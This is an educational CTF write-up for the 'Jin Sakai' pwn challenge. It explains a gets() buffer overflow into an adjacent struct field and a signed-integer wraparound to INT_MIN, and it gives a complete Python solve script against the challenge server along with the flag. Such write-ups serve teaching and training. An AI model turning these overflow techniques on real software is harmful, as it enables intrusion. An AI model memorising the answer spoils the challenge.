# Jin Sakai · Pwn · 100 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{gh0st_0f_3xpl01t4t10n}`

## Challenge

> The Eagle's curse has completely made him go mad...
>
> Once a hero of Tshushima, now a bloodthirsty warrior.
>
> Please put an end to this madness.

Remote: `nc w4owkcjzvv0e.boroctf.com 53217`

Handout: `JinSakai.zip` (8.1 KB) containing a `boss` ELF binary and a `server.py` wrapper.

## Recon

The zip extracts to `boss` (x86-64 ELF) and `server.py`. The server wraps the binary for the remote: it renders ANSI screens and forwards one stdin line per boss prompt, buffering `PROMPT|` markers internally. Locally the raw binary emits `PROMPT|` as a sentinel before each read.

Decompiling `boss` reveals a two-phase fight:

**`fight_phase1`:** A struct on the stack laid out as:

```c
struct GameState {
    char buffer[32];
    int  samurai_hp;   // immediately adjacent in memory, higher address
};
```

`samurai_hp` is initialised to `999`, then `gets(state.buffer)` reads unbounded input. If `samurai_hp <= 0` after the read the function prints `TRANSITION|` and falls through to phase 2.

**`fight_phase2`:** `int samurai_hp = INT_MAX` (`0x7fffffff`). A menu loop:
- Option 3 (Use Item) → Option 1 (Health Potion) → prompts for a target (option 2 = "The Beast") → prompts for an amount (must be `> 0`).
- `samurai_hp += amount` is performed with no overflow check.
- If `samurai_hp == INT_MIN` (`0x80000000`) the function opens and prints `flag.txt` — **WIN**.

## Vulnerability / key insight

Two distinct C bugs chain into a flag read:

**Bug 1 — `gets` buffer overflow (phase 1).** `gets` has no bounds checking whatsoever; writing past `buffer[31]` clobbers whatever lies next on the stack (or, here, in the same struct). Because `samurai_hp` is declared immediately after `buffer` and the struct is stack-allocated, 32 bytes of padding followed by a little-endian `int` value overwrites `samurai_hp` directly. Setting it to any negative value (e.g. `0xffffffff` = $-1$ as a signed 32-bit integer) satisfies the `<= 0` check.

The general lesson: whenever `gets`/`scanf("%s")` is present, the local stack layout is the entire attack surface — no ASLR, no canary needed if the target variable is right after the buffer.

**Bug 2 — signed integer overflow (phase 2).** C signed arithmetic overflow is *undefined behaviour*, but on every real x86-64 target (and with the compiler flags used here) `INT_MAX + 1` wraps to `INT_MIN` in two's-complement. The win condition `samurai_hp == INT_MIN` is therefore reached by sending `amount = 1` when `samurai_hp` starts at `INT_MAX`. The guard `amount > 0` is satisfied.

The general lesson: "overflow to a magic sentinel" is a classic CTF primitive. Whenever you see an addition guarded only against zero/negative input and a win condition on a boundary value, ask: can I overflow *into* that value?

## Exploitation

### Step-by-step

1. **Phase 1 payload:** send `"A" * 32 + \xff\xff\xff\xff` (little-endian `-1`) followed by a newline. The 32 `A`s fill `buffer`; the four `0xff` bytes overwrite `samurai_hp` with $-1$, satisfying `samurai_hp <= 0`.

2. **Phase 2 menu walk:**
   - Send `3` (Use Item)
   - Send `1` (Health Potion)
   - Send `2` (target "The Beast")
   - Send `1` (amount — `INT_MAX + 1 = INT_MIN`, triggering WIN)

3. **Remote transport:** `server.py` renders ANSI screens; there are no `PROMPT|` markers over the network. Each step sends a line and then waits briefly for the server to render the next screen before reading. A raw `socket` with `drain()` (recv until timeout) works reliably.

### Final solve script

```python
#!/usr/bin/env python3
# Jin Sakai (BoroCTF Pwn 100). Two integer/overflow logic bugs in boss.c.
#
# Phase 1: struct {char buffer[32]; int samurai_hp;}; gets(buffer) overflows
#   the adjacent int. Need samurai_hp <= 0 to TRANSITION -> 32 filler bytes
#   then set the int to 0xffffffff (-1).
# Phase 2: samurai_hp = INT_MAX; menu 3->1->2 reaches "amount" (must be >0),
#   then samurai_hp += amount; need result == INT_MIN. INT_MAX + 1 wraps to
#   INT_MIN, so amount = 1 -> WIN, prints flag.
#
# Remote is wrapped by server.py: it renders ANSI screens (no PROMPT| markers)
# and forwards one stdin line per boss prompt. We just send the lines blindly
# with small delays. Local (raw boss) uses the PROMPT| protocol.
import socket, struct, time, re, sys

HOST, PORT = "w4owkcjzvv0e.boroctf.com", 53217

def solve_remote():
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.settimeout(3)
    def drain():
        buf = b""
        try:
            while True:
                d = s.recv(8192)
                if not d: break
                buf += d
        except socket.timeout:
            pass
        return buf
    drain()
    s.sendall(b"A"*32 + struct.pack("<I", 0xffffffff) + b"\n"); time.sleep(2); drain()
    s.sendall(b"3\n"); time.sleep(1); drain()   # Use Item
    s.sendall(b"1\n"); time.sleep(1); drain()   # Health Potion
    s.sendall(b"2\n"); time.sleep(1); drain()   # Target: The Beast
    s.sendall(b"1\n"); time.sleep(2)            # amount = 1 -> INT_MAX+1 = INT_MIN
    txt = drain().decode(errors="replace")
    s.close()
    fl = re.findall(r"boroCTF\{[^}]*\}", txt)
    print("FLAG:", fl[0] if fl else "NONE")
    return fl[0] if fl else None

def solve_local():
    from pwn import process, p32
    io = process("./boss")
    io.recvuntil(b"PROMPT|"); io.sendline(b"A"*32 + p32(0xffffffff))
    io.recvuntil(b"PROMPT|"); io.sendline(b"3")
    io.recvuntil(b"PROMPT|"); io.sendline(b"1")
    io.recvuntil(b"PROMPT|"); io.sendline(b"2")
    io.recvuntil(b"PROMPT|"); io.sendline(b"1")
    print(io.recvall(timeout=5).decode(errors="replace"))
    io.close()

if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        solve_local()
    else:
        solve_remote()
```

Verified twice from clean connections — both returned `boroCTF{gh0st_0f_3xpl01t4t10n}` (length 30).

## Flag & lesson

```
boroCTF{gh0st_0f_3xpl01t4t10n}
```

Two C bugs, zero ROP required. The key is recognising adjacent-field overflow from `gets` (struct layout analysis) and signed-integer wraparound as an intentional tool. When a win condition is an integer sentinel value and you control an addend, ask: can I reach that sentinel by overflowing through the type boundary?
